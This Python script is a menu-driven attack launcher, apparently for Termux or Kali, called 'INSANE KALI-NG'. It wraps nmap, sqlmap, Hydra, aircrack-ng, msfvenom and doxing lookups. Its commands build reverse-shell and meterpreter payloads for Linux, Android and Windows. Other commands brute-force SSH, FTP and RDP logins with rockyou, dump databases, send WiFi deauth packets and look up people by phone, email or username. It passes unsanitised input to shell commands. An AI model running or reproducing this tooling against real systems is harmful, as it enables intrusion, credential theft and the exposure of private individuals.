#!/usr/bin/env python3
import os, sys, time, json, socket, shutil, subprocess
R='\033[91m';G='\033[92m';Y='\033[93m';B='\033[94m';M='\033[95m';C='\033[96m';W='\033[97m';S='\033[0m';BLD='\033[1m';DIM='\033[2m'
BANNER=f"""{R}{BLD}
    ╔══════════════════════════════════════════════════════════╗
    ║  {C}██╗  ██╗ █████╗ ██╗     ██╗         {R}██████╗ ██╗    ██╗██╗{C}  ║
    ║  {C}██║ ██╔╝██╔══██╗██║     ██║        {R}██╔═══██╗██║    ██║██║{C}  ║
    ║  {C}█████╔╝ ███████║██║     ██║        {R}██║   ██║██║ █╗ ██║██║{C}  ║
    ║  {C}██╔═██╗ ██╔══██║██║     ██║        {R}██║   ██║██║███╗██║██║{C}  ║
    ║  {C}██║  ██╗██║  ██║███████╗███████╗  {R}╚██████╔╝╚███╔███╔╝███████╗{C}  ║
    ║  {C}╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝  {R} ╚═════╝  ╚══╝╚══╝ ╚══════╝{C}  ║
    ╠══════════════════════════════════════════════════════════╣
    ║  {Y}🔥 INSANE KALI-NG v3.0  --  "Night King"{S}{BLD}                     ║
    ║  {M}Developer: INSANE OWL{S}{BLD}                                           ║
    ║  {G}Merged: @Kali_Linux_Robot + @Kali_Maker_Bot{S}{BLD}                    ║
    ║  {C}PENTEST | OSINT | DOX | EXPLOIT | RECON{S}{BLD}                        ║
    ╚══════════════════════════════════════════════════════════╝{S}"""

def spin(text,d=0.7):
    f=["⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⠏"];e=time.time()+d;i=0
    while time.time()<e:
        sys.stdout.write(f"\r{C}[{f[i%len(f)]}]{S} {text}  ");sys.stdout.flush();time.sleep(0.07);i+=1
    sys.stdout.write(f"\r{G}[V]{S} {text}\n")

def check_tool(name,pkg=None):
    spin(f"Checking {name}...",0.3)
    if shutil.which(name) or os.path.exists(f"/data/data/com.termux/files/usr/bin/{name}"):
        print(f"  {G}V{S} {name}");return True
    if pkg:print(f"  {Y} Installing {pkg}...{S}");subprocess.run(["pkg","install",pkg,"-y"],capture_output=True);return shutil.which(name)is not None
    return False

def run(cmd,timeout=300):
    print(f"\n{C}[Y]EXEC{C}----------------------------{S}")
    print(f"{C}|{S} {Y}$ {cmd}{S}");print(f"{C}------------------------------{S}\n")
    try:r=subprocess.run(cmd,shell=True,timeout=timeout);return r.returncode==0
    except:print(f"{R}[!] Error{S}");return False

def clear():os.system("clear"if os.name=="posix"else"cls")

def hdr(title,clr):
    clear();print(f"{clr}{BLD}");print(f"    ============================================")
    print(f"     {title}");print(f"    ============================================");print(f"{S}\n")

def menu_recon():
    while True:
        hdr("RECON & NETWORK SCANNING",G)
        print(f"  {G}1{S}  Nmap Service Scan\n  {G}2{S}  Nmap Full\n  {G}3{S}  Nmap All Ports\n  {G}4{S}  Masscan\n  {G}5{S}  Ping\n  {G}6{S}  Netcat\n  {G}7{S}  Traceroute\n  {R}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[G]Recon[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":t=input("Target: ");check_tool("nmap","nmap");run(f"nmap -sV {t}")
        elif c=="2":t=input("Target: ");check_tool("nmap","nmap");run(f"nmap -sS -sV -O -sC {t}")
        elif c=="3":t=input("Target: ");check_tool("nmap","nmap");run(f"nmap -p- {t}")
        elif c=="4":t=input("CIDR: ");check_tool("masscan","masscan");run(f"masscan {t} -p1-65535 --rate=1000")
        elif c=="5":t=input("Target: ");run(f"ping -c 4 {t}")
        elif c=="6":t=input("Host: ");p=input("Port: ");run(f"nc -zv {t} {p}")
        elif c=="7":t=input("Target: ");check_tool("traceroute","traceroute");run(f"traceroute {t}")
        input(f"\n{Y}[ENTER]{S}")

def menu_web():
    while True:
        hdr("WEB APPLICATION ATTACK",R)
        print(f"  {R}1{S}  SQLmap DBs\n  {R}2{S}  SQLmap Tables\n  {R}3{S}  Gobuster\n  {R}4{S}  Nikto\n  {R}5{S}  WPScan\n  {R}6{S}  WhatWeb\n  {R}7{S}  Wfuzz\n  {R}8{S}  Dirb\n  {R}9{S}  Commix\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[R]Web[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":u=input("URL: ");check_tool("sqlmap","sqlmap");run(f"sqlmap -u '{u}' --batch --dbs")
        elif c=="2":u=input("URL: ");d=input("DB: ");check_tool("sqlmap","sqlmap");run(f"sqlmap -u '{u}' --batch -D {d} --tables")
        elif c=="3":u=input("URL: ");check_tool("gobuster","gobuster");run(f"gobuster dir -u {u} -w $PREFIX/share/wordlists/dirb/common.txt")
        elif c=="4":t=input("Target: ");check_tool("nikto","nikto");run(f"nikto -h {t}")
        elif c=="5":u=input("WP URL: ");check_tool("wpscan","wpscan");run(f"wpscan --url {u} --enumerate u")
        elif c=="6":u=input("URL: ");check_tool("whatweb","whatweb");run(f"whatweb {u}")
        elif c=="7":u=input("URL: ");check_tool("wfuzz","wfuzz");run(f"wfuzz -c -w $PREFIX/share/wfuzz/general/common.txt {u}")
        elif c=="8":u=input("URL: ");check_tool("dirb","dirb");run(f"dirb {u} $PREFIX/share/dirb/wordlists/common.txt")
        elif c=="9":u=input("URL: ");check_tool("commix","commix");run(f"commix --url={u}")
        input(f"\n{Y}[ENTER]{S}")

def menu_brute():
    while True:
        hdr("BRUTE FORCE & CRACKING",Y)
        print(f"  {Y}1{S}  Hydra SSH\n  {Y}2{S}  Hydra FTP\n  {Y}3{S}  Hydra RDP\n  {Y}4{S}  Hydra HTTP\n  {Y}5{S}  John\n  {Y}6{S}  Hashcat\n  {Y}7{S}  Medusa\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[Y]Brute[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":t=input("IP: ");u=input("User [root]: ")or"root";check_tool("hydra","hydra");run(f"hydra -l {u} -P $PREFIX/share/wordlists/rockyou.txt -t 4 ssh://{t}")
        elif c=="2":t=input("IP: ");u=input("User [admin]: ")or"admin";check_tool("hydra","hydra");run(f"hydra -l {u} -P $PREFIX/share/wordlists/rockyou.txt -t 4 ftp://{t}")
        elif c=="3":t=input("IP: ");u=input("User [administrator]: ")or"administrator";check_tool("hydra","hydra");run(f"hydra -l {u} -P $PREFIX/share/wordlists/rockyou.txt -t 4 rdp://{t}")
        elif c=="4":t=input("URL: ");check_tool("hydra","hydra");run(f"hydra -l admin -P $PREFIX/share/wordlists/rockyou.txt {t} http-post-form \"/login.php:user=^USER^&pass=^PASS^:F=incorrect\"")
        elif c=="5":f=input("Hash file: ");check_tool("john","john");run(f"john --wordlist=$PREFIX/share/wordlists/rockyou.txt {f}")
        elif c=="6":f=input("Hash file: ");m=input("Mode [0]: ")or"0";check_tool("hashcat","hashcat");run(f"hashcat -m {m} -a 0 {f} $PREFIX/share/wordlists/rockyou.txt")
        elif c=="7":t=input("IP: ");check_tool("medusa","medusa");run(f"medusa -h {t} -u admin -P $PREFIX/share/wordlists/rockyou.txt -M ssh")
        input(f"\n{Y}[ENTER]{S}")

def menu_osint():
    while True:
        hdr("OSINT & RECONNAISSANCE",C)
        print(f"  {C}1{S}  Sherlock\n  {C}2{S}  theHarvester\n  {C}3{S}  WhoIS\n  {C}4{S}  DNS Recon\n  {C}5{S}  DNS Enum\n  {C}6{S}  Sublist3r\n  {C}7{S}  Holehe\n  {C}8{S}  WhatWeb\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[C]OSINT[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":u=input("Username: ");check_tool("sherlock","sherlock");run(f"sherlock {u}")
        elif c=="2":d=input("Domain: ");check_tool("theharvester","theharvester");run(f"theharvester -d {d} -b google")
        elif c=="3":d=input("Domain: ");check_tool("whois","whois");run(f"whois {d}")
        elif c=="4":d=input("Domain: ");check_tool("dnsrecon","dnsrecon");run(f"dnsrecon -d {d} -t std")
        elif c=="5":d=input("Domain: ");check_tool("dnsenum","dnsenum");run(f"dnsenum {d}")
        elif c=="6":d=input("Domain: ");check_tool("sublist3r","sublist3r");run(f"sublist3r -d {d}")
        elif c=="7":e=input("Email: ");check_tool("holehe","holehe");run(f"holehe {e}")
        elif c=="8":u=input("URL: ");check_tool("whatweb","whatweb");run(f"whatweb {u}")
        input(f"\n{Y}[ENTER]{S}")

def menu_exploit():
    while True:
        hdr("EXPLOITATION",M)
        print(f"  {M}1{S}  SearchSploit\n  {M}2{S}  MSF PortScan\n  {M}3{S}  MSF Console\n  {M}4{S}  Commix\n  {M}5{S}  MSFVenom Linux\n  {M}6{S}  MSFVenom Android\n  {M}7{S}  MSFVenom Windows\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[M]Exploit[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":q=input("Query: ");check_tool("searchsploit","exploitdb");run(f"searchsploit {q}")
        elif c=="2":t=input("Target: ");check_tool("msfconsole","metasploit");run(f"msfconsole -q -x 'use auxiliary/scanner/portscan/tcp; set RHOSTS {t}; run; exit'")
        elif c=="3":check_tool("msfconsole","metasploit");run("msfconsole -q")
        elif c=="4":u=input("URL: ");check_tool("commix","commix");run(f"commix --url={u}")
        elif c=="5":ip=input("LHOST: ");p=input("LPORT: ");run(f"msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={p} -f elf -o payload.elf")
        elif c=="6":ip=input("LHOST: ");p=input("LPORT: ");run(f"msfvenom -p android/meterpreter/reverse_tcp LHOST={ip} LPORT={p} -o payload.apk")
        elif c=="7":ip=input("LHOST: ");p=input("LPORT: ");run(f"msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={p} -f exe -o payload.exe")
        input(f"\n{Y}[ENTER]{S}")

def menu_dox():
    while True:
        hdr("DOX / PHONE / IP LOOKUP",Y)
        print(f"  {Y}1{S}  Phone Lookup\n  {Y}2{S}  IP Geo\n  {Y}3{S}  DNS Resolve\n  {Y}4{S}  Reverse DNS\n  {Y}5{S}  Port Check\n  {Y}6{S}  Gravatar\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[Y]Dox[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":n=input("Phone (+code): ");run(f"python3 -c \"import phonenumbers as p; x=p.parse('{n}'); print('Country:',x.country_code); print('Number:',x.national_number); print('Location:',p.geocoder.description_for_number(x,'en')); print('Carrier:',p.carrier.name_for_number(x,'en'))\"")
        elif c=="2":t=input("IP: ");run(f"curl -s ipinfo.io/{t} | python3 -m json.tool")
        elif c=="3":d=input("Domain: ");run(f"python3 -c \"import socket; print(socket.gethostbyname('{d}'))\"")
        elif c=="4":t=input("IP: ");run(f"python3 -c \"import socket; print(socket.gethostbyaddr('{t}')[0])\" 2>/dev/null||echo 'No PTR'")
        elif c=="5":t=input("Host: ");p=input("Port: ");run(f"python3 -c \"import socket; s=socket.socket(); s.settimeout(3); print('OPEN' if s.connect_ex(('{t}',{p}))==0 else 'CLOSED'); s.close()\"")
        elif c=="6":e=input("Email: ");run(f"python3 -c \"import hashlib; print('Gravatar: https://gravatar.com/avatar/'+hashlib.md5('{e}'.encode()).hexdigest())\"")
        input(f"\n{Y}[ENTER]{S}")

def menu_wireless():
    while True:
        hdr("WIRELESS AUDIT",B)
        print(f"  {B}1{S}  Monitor Mode\n  {B}2{S}  Scan Networks\n  {B}3{S}  Capture Handshake\n  {B}4{S}  Crack WPA\n  {B}5{S}  Deauth\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[B]WiFi[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":check_tool("airmon-ng","aircrack-ng");run("airmon-ng start wlan0")
        elif c=="2":run("airodump-ng wlan0mon")
        elif c=="3":b=input("BSSID: ");ch=input("Ch: ");f=input("File: ");run(f"airodump-ng -c {ch} --bssid {b} -w {f} wlan0mon")
        elif c=="4":f=input("File: ");run(f"aircrack-ng -w $PREFIX/share/wordlists/rockyou.txt {f}")
        elif c=="5":b=input("BSSID: ");run(f"aireplay-ng -0 5 -a {b} wlan0mon")
        input(f"\n{Y}[ENTER]{S}")

def menu_sniff():
    while True:
        hdr("SNIFFING & MITM",B)
        print(f"  {B}1{S}  Tcpdump\n  {B}2{S}  TShark\n  {B}3{S}  Bettercap\n  {W}0{S}  Back")
        c=input(f"\n[C][Y]OWL[C]-[B]Sniff[C]\n#> {S}").strip()
        if c=="0":break
        elif c=="1":i=input("IFACE [wlan0]: ")or"wlan0";run(f"tcpdump -i {i}")
        elif c=="2":i=input("IFACE [wlan0]: ")or"wlan0";check_tool("tshark","tshark");run(f"tshark -i {i}")
        elif c=="3":check_tool("bettercap","bettercap");run("bettercap -eval 'net.probe on; net.show'")
        input(f"\n{Y}[ENTER]{S}")

def auto_recon():
    hdr("AUTO FULL RECON",W)
    t=input(f"[?] Target: ");n=t.replace(".","_").replace("/","_")
    d=os.path.expanduser(f"~/KALI-OWL_results_{n}");os.makedirs(d,exist_ok=True)
    print(f"\n{Y}[!] Results -> {d}/{S}\n")
    spin("Ping...",0.3);run(f"ping -c 4 {t}|tee {d}/ping.txt")
    check_tool("nmap","nmap");spin("Nmap...",0.3);run(f"nmap -sV -sC -oN {d}/nmap.txt {t}")
    check_tool("whois","whois");spin("WhoIS...",0.3);run(f"whois {t}|head -30|tee {d}/whois.txt")
    spin("IP...",0.3);run(f"curl -s ipinfo.io/{t}|tee {d}/ipinfo.txt")
    print(f"\n{G}[V] Reports: {d}{S}");input(f"\n{Y}[ENTER]{S}")

def auto_dox():
    hdr("AUTO OSINT DOX",Y)
    print(f"  {Y}1{S}  By Username\n  {Y}2{S}  By Email\n  {Y}3{S}  By Phone\n  {Y}4{S}  By IP\n  {W}0{S}  Back")
    c=input(f"\n[C][Y]OWL[C]-[Y]Dox[C]\n#> {S}").strip()
    if c=="1":u=input("Username: ");check_tool("sherlock","sherlock");run(f"sherlock {u}")
    elif c=="2":e=input("Email: ");check_tool("holehe","holehe");run(f"holehe {e}")
    elif c=="3":n=input("Phone: ");run(f"python3 -c \"import phonenumbers as p; x=p.parse('{n}'); print('Location:',p.geocoder.description_for_number(x,'en')); print('Carrier:',p.carrier.name_for_number(x,'en'))\"")
    elif c=="4":t=input("IP: ");run(f"curl -s ipinfo.io/{t}|python3 -m json.tool")
    input(f"\n{Y}[ENTER]{S}")

def install_all():
    hdr("INSTALLING ALL TOOLS",G)
    pkgs=["nmap","hydra","sqlmap","gobuster","nikto","whois","dnsrecon","whatweb","wfuzz","dirb","john","hashcat","medusa","sherlock","theharvester","dnsenum","sublist3r","holehe","commix","aircrack-ng","tshark","bettercap","traceroute","masscan"]
    print(f"{Y}[!] Installing {len(pkgs)} packages...\n{S}")
    subprocess.run(["pip","install","phonenumbers","colorama","requests"],capture_output=True)
    for pkg in pkgs:
        spin(pkg,0.2);r=subprocess.run(["pkg","install",pkg,"-y"],capture_output=True)
        print(f"  {'V' if r.returncode==0 else '?'} {pkg}")
    print(f"\n{G}[V] Done!{S}");input(f"\n{Y}[ENTER]{S}")

def about():
    clear();print(f"{M}{BLD}")
    print("    ============================================")
    print("       INSANE KALI-NG v3.0")
    print("       'Night King' Edition")
    print("    ============================================")
    print(f"{S}")
    print(f"  Developer: {Y}INSANE OWL{S}")
    print(f"  Version:   3.0")
    print(f"  Platform:  Termux / Kali Linux")
    print(f"\n  COMBINED:")
    print(f"    {G}  @Kali_Linux_Robot{S}  - Pentesting")
    print(f"    {Y}  @Kali_Maker_Bot{S}   - OSINT/Dox")
    print(f"\n  50+ attacks | 8 modules")
    print(f"  For authorized testing only")
    print(f"\n  GitHub: github.com/insaneowl-spec/INSANE_KALI-NG")
    input(f"\n{Y}[ENTER]{S}")

def main():
    try:
        while True:
            clear();print(BANNER)
            print(f"{C}==== MAIN MENU ================================{S}\n")
            items=[("1","RECON & SCANNING","nmap, masscan",G),("2","WEB ATTACK","sqlmap, gobuster",R),("3","BRUTE FORCE","hydra, john",Y),("4","OSINT","sherlock, harvester",C),("5","EXPLOIT","metasploit, commix",M),("6","DOX / IP","phone, geo",Y),("7","WIRELESS","aircrack",B),("8","SNIFFING","tcpdump",B),("9","AUTO RECON","all-in-one",W),("10","AUTO DOX","all-in-one",Y),("11","INSTALL ALL","bulk setup",G),("12","ABOUT","info",M),("0","EXIT","leave",R)]
            for num,name,desc,clr in items:
                print(f"  {clr}{num}{S}  {clr}{name}{S}")
                print(f"     {desc}")
            c=input(f"\n#> {S}").strip()
            if c=="0":print(f"\n{R}Exiting.{S}\n{M}~ INSANE OWL{S}\n");break
            elif c=="1":menu_recon()
            elif c=="2":menu_web()
            elif c=="3":menu_brute()
            elif c=="4":menu_osint()
            elif c=="5":menu_exploit()
            elif c=="6":menu_dox()
            elif c=="7":menu_wireless()
            elif c=="8":menu_sniff()
            elif c=="9":auto_recon()
            elif c=="10":auto_dox()
            elif c=="11":install_all()
            elif c=="12":about()
    except KeyboardInterrupt:print(f"\n\n{R}Exiting.{S}\n{M}~ INSANE OWL{S}\n")
if __name__=="__main__":main()
